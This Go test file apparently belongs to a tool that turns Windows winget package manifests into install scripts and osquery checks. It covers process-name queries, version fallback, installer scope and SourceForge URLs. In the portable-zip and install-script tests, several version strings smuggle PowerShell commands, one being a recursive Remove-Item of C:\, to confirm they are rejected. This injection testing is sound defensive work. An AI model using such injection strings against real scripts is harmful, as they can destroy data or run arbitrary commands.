				upgradeCode:       "{ABCDEF}",
			},
		},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			srv := newTestServer(t, c.cfg)
			t.Cleanup(srv.Close)

			gc, err := github.NewClient(github.WithHTTPClient(srv.Client()), github.WithURLs(new(srv.URL+"/"), nil))
			require.NoError(t, err)

			i := wingetIngester{
				logger:       slog.New(slog.DiscardHandler),
				githubClient: gc,
			}

			out, err := i.ingestOne(ctx, c.inputApp)
			if c.wantErr != "" {
				require.ErrorContains(t, err, c.wantErr)
				return
			}
			require.NoError(t, err)
			if c.wantExists != "" {
				require.Equal(t, c.wantExists, out.Queries.Exists)
			}
			if c.wantPatched != "" {
				require.Equal(t, c.wantPatched, out.Queries.Patched)
			}
			if c.wantPatchedContains != "" {
				require.Contains(t, out.Queries.Patched, c.wantPatchedContains)
			}
			switch {
			case c.inputApp.UpgradeCode != "":
				require.Equal(t, c.inputApp.UpgradeCode, out.UpgradeCode)
			case c.inputApp.IgnoreUpgradeCode:
				require.Empty(t, out.UpgradeCode)
			default:
				require.Equal(t, c.cfg.upgradeCode, out.UpgradeCode)
			}
			wantOpen := c.wantOpen
			if wantOpen == "" {
				// The managed "is app open" query matches a process named "<title>.exe".
				wantOpen = "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) = 'foo.exe');"
			}
			require.Equal(t, wantOpen, out.Queries.Open)
		})
	}
}

func TestWindowsOpenQuery(t *testing.T) {
	cases := []struct {
		name    string
		names   []string
		prefix  string
		want    string
		wantErr string
	}{
		{
			name: "default is <name>.exe",
			want: "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) = 'android studio.exe');",
		},
		{
			name:  "empty list is the default",
			names: []string{},
			want:  "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) = 'android studio.exe');",
		},
		{
			name:  "single name",
			names: []string{"studio64.exe"},
			want:  "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) = 'studio64.exe');",
		},
		{
			name:  "names keep manifest order",
			names: []string{"idea.exe", "idea64.exe"},
			want:  "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) IN ('idea.exe','idea64.exe'));",
		},
		{
			name:  "names are lowercased and escaped",
			names: []string{"O'Reilly.exe"},
			want:  "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) = 'o''reilly.exe');",
		},
		{
			name:  "names are trimmed",
			names: []string{" studio64.exe "},
			want:  "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) = 'studio64.exe');",
		},
		{
			name:   "prefix",
			prefix: "OneDrive",
			want:   "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) LIKE 'onedrive%');",
		},
		{
			name:   "prefix is escaped",
			prefix: "o'drive",
			want:   "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) LIKE 'o''drive%');",
		},
		{
			name:   "prefix LIKE wildcards match literally",
			prefix: `Foo_Bar%\`,
			want:   `SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) LIKE 'foo\_bar\%\\%' ESCAPE '\');`,
		},
		{name: "blank name", names: []string{"studio64.exe", " "}, wantErr: "blank name"},
		{name: "blank prefix", prefix: " ", wantErr: "is blank"},
		{name: "names and prefix", names: []string{"studio64.exe"}, prefix: "studio", wantErr: "can't both be set"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, err := windowsOpenQuery("Android Studio", c.names, c.prefix)
			if c.wantErr != "" {
				require.ErrorContains(t, err, c.wantErr)
				return
			}
			require.NoError(t, err)
			require.Equal(t, c.want, got)
		})
	}
}

type serverConfig struct {
	productCode       string
	installerType     string
	installerScope    string
	installerArch     string
	installerProdCode string
	upgradeCode       string
	displayVersion    string
	installerURL      string
	// installerEntryType overrides the per-installer InstallerType; empty means installerType.
	installerEntryType string
	// installers replaces the single installer built from the fields above.
	installers []installer
}

func newTestServer(t *testing.T, cfg serverConfig) *httptest.Server {
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {

		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo":
			content := []github.RepositoryContent{{
				Name: ptr.String("1.0"),
				Type: ptr.String("dir"),
			}}
			require.NoError(t, json.NewEncoder(w).Encode(content))

		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/1.0/Foo.installer.yaml":
			entryType := cfg.installerEntryType
			if entryType == "" {
				entryType = cfg.installerType
			}
			installers := cfg.installers
			if installers == nil {
				installers = []installer{
					{
						Architecture:  cfg.installerArch,
						InstallerType: entryType,
						InstallerURL:  cfg.installerURL,
						ProductCode:   cfg.installerProdCode,
						Scope:         cfg.installerScope,
					},
				}
			}
			manifest := installerManifest{
				ProductCode:    cfg.productCode,
				InstallerType:  cfg.installerType,
				Scope:          cfg.installerScope,
				PackageVersion: "1.0",
				AppsAndFeaturesEntries: []appsAndFeaturesEntries{
					{UpgradeCode: cfg.upgradeCode, DisplayVersion: cfg.displayVersion},
				},
				Installers: installers,
			}

			bytes, err := yaml.Marshal(manifest)
			require.NoError(t, err)

			str := string(bytes)
			content := &github.RepositoryContent{
				Name:    ptr.String("Foo"),
				Content: &str,
			}
			require.NoError(t, json.NewEncoder(w).Encode(content))

		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/1.0/Foo.locale.en-US.yaml":
			lManifest := localeManifest{
				PackageName: "foo",
				Publisher:   "Bar, Inc.",
			}

			bytes, err := yaml.Marshal(lManifest)
			require.NoError(t, err)

			str := string(bytes)
			content := &github.RepositoryContent{
				Name:    ptr.String("Foo"),
				Content: &str,
			}
			require.NoError(t, json.NewEncoder(w).Encode(content))

		default:
			w.WriteHeader(http.StatusBadRequest)
			t.Fatalf("unexpected path %s", r.URL.Path)
		}
	}))
}

// newTwoVersionServer serves a package with version dirs 2.0 and 1.0; the 2.0 installer
// manifest responds with the given status.
func newTwoVersionServer(t *testing.T, latestInstallerStatus int) *httptest.Server {
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		writeYAMLContent := func(v any) {
			bytes, err := yaml.Marshal(v)
			if err != nil {
				t.Errorf("marshaling fixture: %v", err)
				return
			}
			str := string(bytes)
			content := &github.RepositoryContent{Name: new("Foo"), Content: &str}
			if err := json.NewEncoder(w).Encode(content); err != nil {
				t.Errorf("encoding fixture: %v", err)
			}
		}
		manifest := installerManifest{
			ProductCode:    "{ABCDEF}",
			InstallerType:  "msi",
			Scope:          "machine",
			PackageVersion: "1.0",
			Installers: []installer{
				{Architecture: "x64", InstallerType: "msi", ProductCode: "{ABCDEF}", Scope: "machine"},
			},
		}

		switch r.URL.Path {
		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo":
			content := []github.RepositoryContent{
				{Name: new("2.0"), Type: new("dir")},
				{Name: new("1.0"), Type: new("dir")},
			}
			if err := json.NewEncoder(w).Encode(content); err != nil {
				t.Errorf("encoding fixture: %v", err)
			}

		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/2.0/Foo.installer.yaml":
			w.WriteHeader(latestInstallerStatus)
			_, _ = w.Write([]byte(`{"message": "gitmon refuses to schedule us"}`))

		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/1.0/Foo.installer.yaml":
			writeYAMLContent(manifest)

		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/1.0/Foo.locale.en-US.yaml":
			writeYAMLContent(localeManifest{PackageName: "foo", Publisher: "Bar, Inc."})

		default:
			w.WriteHeader(http.StatusBadRequest)
			t.Errorf("unexpected path %s", r.URL.Path)
		}
	}))
}

func TestIngestOneVersionWalk(t *testing.T) {
	ctx := context.Background()
	input := inputApp{
		Name:              "Foo",
		UniqueIdentifier:  "Foo",
		PackageIdentifier: "Foo",
		Slug:              "foo/windows",
		InstallerArch:     "x64",
		InstallerType:     "msi",
		InstallerScope:    "machine",
	}

	newIngester := func(srv *httptest.Server) *wingetIngester {
		gc, err := github.NewClient(github.WithHTTPClient(srv.Client()), github.WithURLs(new(srv.URL+"/"), nil))
		require.NoError(t, err)
		return &wingetIngester{logger: slog.New(slog.DiscardHandler), githubClient: gc}
	}

	t.Run("404 on the latest version dir falls through to the next", func(t *testing.T) {
		srv := newTwoVersionServer(t, http.StatusNotFound)
		t.Cleanup(srv.Close)

		out, err := newIngester(srv).ingestOne(ctx, input)
		require.NoError(t, err)
		require.Equal(t, "1.0", out.Version)
	})

	t.Run("429 on the latest version dir fails the app instead of downgrading", func(t *testing.T) {
		srv := newTwoVersionServer(t, http.StatusTooManyRequests)
		t.Cleanup(srv.Close)

		_, err := newIngester(srv).ingestOne(ctx, input)
		require.Error(t, err)
		require.ErrorContains(t, err, "429")
		require.True(t, isTransientGitHubError(err), "the caller must recognize this error and skip the app")
	})

	t.Run("504 on the latest version dir fails the app instead of downgrading", func(t *testing.T) {
		srv := newTwoVersionServer(t, http.StatusGatewayTimeout)
		t.Cleanup(srv.Close)

		_, err := newIngester(srv).ingestOne(ctx, input)
		require.Error(t, err)
		require.ErrorContains(t, err, "504")
		require.True(t, isTransientGitHubError(err), "the caller must recognize this error and skip the app")
	})
}

func TestIngestLocaleFallback(t *testing.T) {
	ctx := context.Background()
	var requested []string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		writeYAMLContent := func(v any) {
			bytes, err := yaml.Marshal(v)
			if err != nil {
				t.Errorf("marshaling fixture: %v", err)
				return
			}
			str := string(bytes)
			content := &github.RepositoryContent{Name: new("Foo"), Content: &str}
			if err := json.NewEncoder(w).Encode(content); err != nil {
				t.Errorf("encoding fixture: %v", err)
			}
		}

		requested = append(requested, r.URL.Path)
		switch r.URL.Path {
		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo":
			content := []github.RepositoryContent{{Name: new("1.0"), Type: new("dir")}}
			if err := json.NewEncoder(w).Encode(content); err != nil {
				t.Errorf("encoding fixture: %v", err)
			}

		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/1.0/Foo.installer.yaml":
			writeYAMLContent(installerManifest{
				ProductCode:    "{ABCDEF}",
				InstallerType:  "msi",
				Scope:          "machine",
				PackageVersion: "1.0",
				Installers: []installer{
					{Architecture: "x64", InstallerType: "msi", ProductCode: "{ABCDEF}", Scope: "machine"},
				},
			})

		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/1.0/Foo.locale.en-US.yaml":
			w.WriteHeader(http.StatusNotFound)
			_, _ = w.Write([]byte(`{"message": "Not Found"}`))

		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/1.0/Foo.locale.en.yaml":
			writeYAMLContent(localeManifest{PackageName: "foo", Publisher: "Bar, Inc."})

		default:
			w.WriteHeader(http.StatusBadRequest)
			t.Errorf("unexpected path %s", r.URL.Path)
		}
	}))
	t.Cleanup(srv.Close)

	gc, err := github.NewClient(github.WithHTTPClient(srv.Client()), github.WithURLs(new(srv.URL+"/"), nil))
	require.NoError(t, err)
	i := &wingetIngester{logger: slog.New(slog.DiscardHandler), githubClient: gc}

	out, err := i.ingestOne(ctx, inputApp{
		Name:              "Foo",
		UniqueIdentifier:  "Foo",
		PackageIdentifier: "Foo",
		Slug:              "foo/windows",
		InstallerArch:     "x64",
		InstallerType:     "msi",
		InstallerScope:    "machine",
	})
	require.NoError(t, err)
	require.Equal(t, "1.0", out.Version)
	require.Contains(t, out.Queries.Exists, "publisher = 'Bar, Inc.'")
	require.Contains(t, requested, "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/1.0/Foo.locale.en.yaml")
}

func TestIngestUndeclaredScope(t *testing.T) {
	tempDir := t.TempDir()
	installScript := path.Join(tempDir, "install_script.ps1")
	uninstallScript := path.Join(tempDir, "uninstall_script.ps1")
	require.NoError(t, os.WriteFile(installScript, []byte("install"), 0o644))
	require.NoError(t, os.WriteFile(uninstallScript, []byte("uninstall"), 0o644))

	exe := func(scope, name string) installer {
		return installer{Architecture: "x64", InstallerType: "nullsoft", Scope: scope, InstallerURL: "https://example.com/" + name}
	}
	burn := func(scope, name string) installer {
		inst := exe(scope, name)
		inst.InstallerType = "burn"
		return inst
	}
	msi := installer{Architecture: "x64", InstallerType: "wix", InstallerURL: "https://example.com/foo.msi"}
	arm := installer{Architecture: "arm64", InstallerType: "nullsoft", InstallerURL: "https://example.com/arm64.exe"}

	cases := []struct {
		name       string
		scope      string
		installers []installer
		want       string // empty means no installer matches
	}{
		{"undeclared matches machine", "machine", []installer{arm, msi, exe("", "foo.exe")}, "foo.exe"},
		{"undeclared matches user", "user", []installer{msi, exe("", "foo.exe")}, "foo.exe"},
		{"declared still matches", "machine", []installer{exe("machine", "foo.exe"), msi}, "foo.exe"},
		{"declared wins when listed last", "machine", []installer{exe("", "any.exe"), exe("machine", "machine.exe")}, "machine.exe"},
		{"declared wins over a better URL extension", "machine", []installer{exe("", "any.exe"), burn("machine", "download")}, "download"},
		{"URL extension breaks a tie", "machine", []installer{burn("", "download"), exe("", "foo.exe")}, "foo.exe"},
		{"first of equals wins", "machine", []installer{exe("", "first.exe"), exe("", "second.exe")}, "first.exe"},
		{"conflicting scope doesn't match", "machine", []installer{exe("user", "foo.exe")}, ""},
		{"empty input scope doesn't match a declared one", "", []installer{exe("machine", "foo.exe")}, ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			srv := newTestServer(t, serverConfig{installers: c.installers})
			t.Cleanup(srv.Close)
			gc, err := github.NewClient(github.WithHTTPClient(srv.Client()), github.WithURLs(new(srv.URL+"/"), nil))
			require.NoError(t, err)
			i := &wingetIngester{logger: slog.New(slog.DiscardHandler), githubClient: gc}

			out, err := i.ingestOne(t.Context(), inputApp{
				Name:                "Foo",
				UniqueIdentifier:    "Foo",
				PackageIdentifier:   "Foo",
				Slug:                "foo/windows",
				InstallerArch:       "x64",
				InstallerType:       "exe",
				InstallerScope:      c.scope,
				InstallScriptPath:   installScript,
				UninstallScriptPath: uninstallScript,
			})
			if c.want == "" {
				require.ErrorContains(t, err, "failed to find installer for app")
				return
			}
			require.NoError(t, err)
			require.Equal(t, "https://example.com/"+c.want, out.InstallerURL)
		})
	}
}

func TestIngestNestedInstallerType(t *testing.T) {
	ctx := context.Background()
	tempDir := t.TempDir()
	installScript := path.Join(tempDir, "install_script.ps1")
	uninstallScript := path.Join(tempDir, "uninstall_script.ps1")
	require.NoError(t, os.WriteFile(installScript, []byte("install"), 0o644))
	require.NoError(t, os.WriteFile(uninstallScript, []byte("uninstall"), 0o644))

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		writeYAMLContent := func(v any) {
			bytes, err := yaml.Marshal(v)
			if err != nil {
				t.Errorf("marshaling fixture: %v", err)
				return
			}
			str := string(bytes)
			content := &github.RepositoryContent{Name: new("Foo"), Content: &str}
			if err := json.NewEncoder(w).Encode(content); err != nil {
				t.Errorf("encoding fixture: %v", err)
			}
		}

		switch r.URL.Path {
		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo":
			content := []github.RepositoryContent{{Name: new("1.0"), Type: new("dir")}}
			if err := json.NewEncoder(w).Encode(content); err != nil {
				t.Errorf("encoding fixture: %v", err)
			}

		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/1.0/Foo.installer.yaml":
			writeYAMLContent(installerManifest{
				InstallerType:  "zip",
				PackageVersion: "1.0",
				Installers: []installer{
					{Architecture: "x64", NestedInstallerType: "exe", Scope: "machine", InstallerURL: "https://example.com/foo.install.zip", InstallerSha256: "AAAA"},
					{Architecture: "x64", NestedInstallerType: "wix", Scope: "machine", InstallerURL: "https://example.com/foo.msi.zip", InstallerSha256: "BBBB"},
				},
			})

		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/1.0/Foo.locale.en-US.yaml":
			writeYAMLContent(localeManifest{PackageName: "foo", Publisher: "Bar, Inc."})

		default:
			w.WriteHeader(http.StatusBadRequest)
			t.Errorf("unexpected path %s", r.URL.Path)
		}
	}))
	t.Cleanup(srv.Close)

	gc, err := github.NewClient(github.WithHTTPClient(srv.Client()), github.WithURLs(new(srv.URL+"/"), nil))
	require.NoError(t, err)
	i := &wingetIngester{logger: slog.New(slog.DiscardHandler), githubClient: gc}

	input := inputApp{
		Name:                "Foo",
		UniqueIdentifier:    "Foo",
		PackageIdentifier:   "Foo",
		Slug:                "foo/windows",
		InstallerArch:       "x64",
		InstallerType:       "zip",
		InstallerScope:      "machine",
		InstallScriptPath:   installScript,
		UninstallScriptPath: uninstallScript,
	}

	out, err := i.ingestOne(ctx, input)
	require.NoError(t, err)
	require.Equal(t, "https://example.com/foo.install.zip", out.InstallerURL, "without a filter the first match wins")

	input.NestedInstallerType = "wix"
	out, err = i.ingestOne(ctx, input)
	require.NoError(t, err)
	require.Equal(t, "https://example.com/foo.msi.zip", out.InstallerURL)
	require.Equal(t, "bbbb", out.SHA256)

	input.NestedInstallerType = "msix"
	_, err = i.ingestOne(ctx, input)
	require.ErrorContains(t, err, "failed to find installer for app")
}

func TestIngestPortableZip(t *testing.T) {
	ctx := t.Context()
	tempDir := t.TempDir()
	installScript := path.Join(tempDir, "install_script.ps1")
	uninstallScript := path.Join(tempDir, "uninstall_script.ps1")
	require.NoError(t, os.WriteFile(installScript, []byte("$version = $PACKAGE_VERSION\n"), 0o644))
	require.NoError(t, os.WriteFile(uninstallScript, []byte("uninstall"), 0o644))

	var mu sync.Mutex
	manifest := installerManifest{
		InstallerType:       "zip",
		NestedInstallerType: "portable",
		PackageVersion:      "2.43.0",
		// A portable zip declares no scope.
		Installers: []installer{
			{Architecture: "x86", InstallerURL: "https://example.com/foo_386.zip", InstallerSha256: "AAAA"},
			{Architecture: "x64", InstallerURL: "https://example.com/foo_amd64.zip", InstallerSha256: "BBBB"},
		},
	}

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		writeYAMLContent := func(v any) {
			bytes, err := yaml.Marshal(v)
			if err != nil {
				t.Errorf("marshaling fixture: %v", err)
				return
			}
			str := string(bytes)
			content := &github.RepositoryContent{Name: new("Foo"), Content: &str}
			if err := json.NewEncoder(w).Encode(content); err != nil {
				t.Errorf("encoding fixture: %v", err)
			}
		}

		switch r.URL.Path {
		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo":
			content := []github.RepositoryContent{{Name: new("2.43.0"), Type: new("dir")}}
			if err := json.NewEncoder(w).Encode(content); err != nil {
				t.Errorf("encoding fixture: %v", err)
			}
		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/2.43.0/Foo.installer.yaml":
			mu.Lock()
			defer mu.Unlock()
			writeYAMLContent(manifest)
		case "/repos/microsoft/winget-pkgs/contents/manifests/f/Foo/2.43.0/Foo.locale.en-US.yaml":
			writeYAMLContent(localeManifest{PackageName: "Foo CLI", Publisher: "Bar"})
		default:
			w.WriteHeader(http.StatusBadRequest)
			t.Errorf("unexpected path %s", r.URL.Path)
		}
	}))
	t.Cleanup(srv.Close)

	gc, err := github.NewClient(github.WithHTTPClient(srv.Client()), github.WithURLs(new(srv.URL+"/"), nil))
	require.NoError(t, err)
	i := &wingetIngester{logger: slog.New(slog.DiscardHandler), githubClient: gc}

	input := inputApp{
		Name:                "Foo CLI",
		UniqueIdentifier:    "Foo CLI",
		PackageIdentifier:   "Foo",
		Slug:                "foo-cli/windows",
		InstallerArch:       "x64",
		InstallerType:       "zip",
		NestedInstallerType: "portable",
		InstallerScope:      "machine",
		OpenProcessNames:    []string{"foo.exe"},
		InstallScriptPath:   installScript,
		UninstallScriptPath: uninstallScript,
	}

	// The install script decides where a portable app goes, so either scope selects it.
	for _, scope := range []string{"machine", "user"} {
		input.InstallerScope = scope
		out, err := i.ingestOne(ctx, input)
		require.NoError(t, err, scope)
		require.Equal(t, "https://example.com/foo_amd64.zip", out.InstallerURL)
		require.Equal(t, "$version = '2.43.0'\n", out.InstallScript)
		require.Equal(t, maintained_apps.GetScriptRef(out.InstallScript), out.InstallScriptRef)
		require.Equal(t, "SELECT 1 FROM programs WHERE name = 'Foo CLI' AND publisher = 'Bar';", out.Queries.Exists)
		require.Contains(t, out.Queries.Patched, "version_compare(version, '2.43.0') < 0")
		require.Equal(t, "SELECT 1 WHERE NOT EXISTS (SELECT 1 FROM processes WHERE LOWER(name) = 'foo.exe');", out.Queries.Open)
	}

	// A zip that wraps an installer still defaults to user scope when the manifest has none.
	mu.Lock()
	manifest.NestedInstallerType = "wix"
	mu.Unlock()
	input.NestedInstallerType = "wix"
	input.InstallerScope = "machine"
	_, err = i.ingestOne(ctx, input)
	require.ErrorContains(t, err, "failed to find installer for app")
	input.InstallerScope = "user"
	_, err = i.ingestOne(ctx, input)
	require.NoError(t, err)

	// A version that could break out of the quoted string isn't written into the script.
	mu.Lock()
	manifest.PackageVersion = "2.43.0'; Remove-Item C:\\ -Recurse #"
	mu.Unlock()
	_, err = i.ingestOne(ctx, input)
	require.ErrorContains(t, err, "can't be embedded in the install script")
}

func TestPreProcessInstallScript(t *testing.T) {
	cases := []struct {
		name    string
		script  string
		version string
		want    string
		wantErr bool
	}{
		{name: "no placeholder", script: "Start-Process $env:INSTALLER_PATH", version: "1.0", want: "Start-Process $env:INSTALLER_PATH"},
		{name: "no placeholder ignores an unusual version", script: "install", version: "1.0 (beta)", want: "install"},
		{name: "bare", script: "$version = $PACKAGE_VERSION\n", version: "2.43.0", want: "$version = '2.43.0'\n"},
		{name: "braces", script: "$version = ${PACKAGE_VERSION}", version: "2.43.0", want: "$version = '2.43.0'"},
		{name: "double quoted", script: `$version = "$PACKAGE_VERSION"`, version: "2.43.0", want: "$version = '2.43.0'"},
		{name: "double quoted braces", script: `$version = "${PACKAGE_VERSION}"`, version: "2.43.0", want: "$version = '2.43.0'"},
		{name: "single quoted", script: "$version = '$PACKAGE_VERSION'", version: "2.43.0", want: "$version = '2.43.0'"},
		{name: "single quoted braces", script: "$version = '${PACKAGE_VERSION}'", version: "2.43.0", want: "$version = '2.43.0'"},
		{name: "every occurrence", script: "$a = $PACKAGE_VERSION; $b = $PACKAGE_VERSION", version: "1.2", want: "$a = '1.2'; $b = '1.2'"},
		{name: "longer variable name is left alone", script: "$PACKAGE_VERSION_FILE", version: "1.2", want: "$PACKAGE_VERSION_FILE"},
		{name: "build metadata", script: "$PACKAGE_VERSION", version: "1.2.3-rc.1+b7_x", want: "'1.2.3-rc.1+b7_x'"},
		{name: "single quote", script: "$PACKAGE_VERSION", version: "1.0'; calc #", wantErr: true},
		{name: "space", script: "$PACKAGE_VERSION", version: "1.0 beta", wantErr: true},
		{name: "subexpression", script: "$PACKAGE_VERSION", version: "$(calc)", wantErr: true},
		{name: "empty", script: "$PACKAGE_VERSION", version: "", wantErr: true},
	}
	for _, tt := range cases {
		t.Run(tt.name, func(t *testing.T) {
			got, err := preProcessInstallScript(tt.script, tt.version)
			if tt.wantErr {
				require.ErrorContains(t, err, "can't be embedded in the install script")
				return
			}
			require.NoError(t, err)
			require.Equal(t, tt.want, got)
		})
	}
}

func TestNormalizeSourceForgeURL(t *testing.T) {
	tests := []struct {
		name string
		in   string
		want string
	}{
		{
			// CrystalDiskMark's manifest omits the suffix, so a bare fetch gets
			// SourceForge's HTML landing page instead of the installer.
			name: "project file URL gets the download suffix",
			in:   "https://sourceforge.net/projects/crystaldiskmark/files/9.0.3/CrystalDiskMark9_0_3.exe",
			want: "https://sourceforge.net/projects/crystaldiskmark/files/9.0.3/CrystalDiskMark9_0_3.exe/download",
		},
		{
			name: "already suffixed URL is left alone",
			in:   "https://sourceforge.net/projects/winscp/files/WinSCP/6.5.6/WinSCP-6.5.6-Setup.exe/download",
			want: "https://sourceforge.net/projects/winscp/files/WinSCP/6.5.6/WinSCP-6.5.6-Setup.exe/download",
		},
		{
			name: "www host is normalized too",
			in:   "https://www.sourceforge.net/projects/foo/files/bar.exe",
			want: "https://www.sourceforge.net/projects/foo/files/bar.exe/download",
		},
		{
			// This host serves the bytes directly; a suffix would 404.
			name: "downloads subdomain is untouched",
			in:   "https://downloads.sourceforge.net/project/crystaldiskmark/9.0.3/CrystalDiskMark9_0_3.exe",
			want: "https://downloads.sourceforge.net/project/crystaldiskmark/9.0.3/CrystalDiskMark9_0_3.exe",
		},
		{
			name: "non-file sourceforge path is untouched",
			in:   "https://sourceforge.net/projects/crystaldiskmark/",
			want: "https://sourceforge.net/projects/crystaldiskmark/",
		},
		{
			name: "other hosts are untouched",
			in:   "https://github.com/owner/repo/releases/download/v1/app.exe",
			want: "https://github.com/owner/repo/releases/download/v1/app.exe",
		},
		{
			name: "query string is preserved",
			in:   "https://sourceforge.net/projects/foo/files/bar.exe?use_mirror=psychz",
			want: "https://sourceforge.net/projects/foo/files/bar.exe/download?use_mirror=psychz",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			assert.Equal(t, tt.want, normalizeSourceForgeURL(tt.in))
		})
	}
}
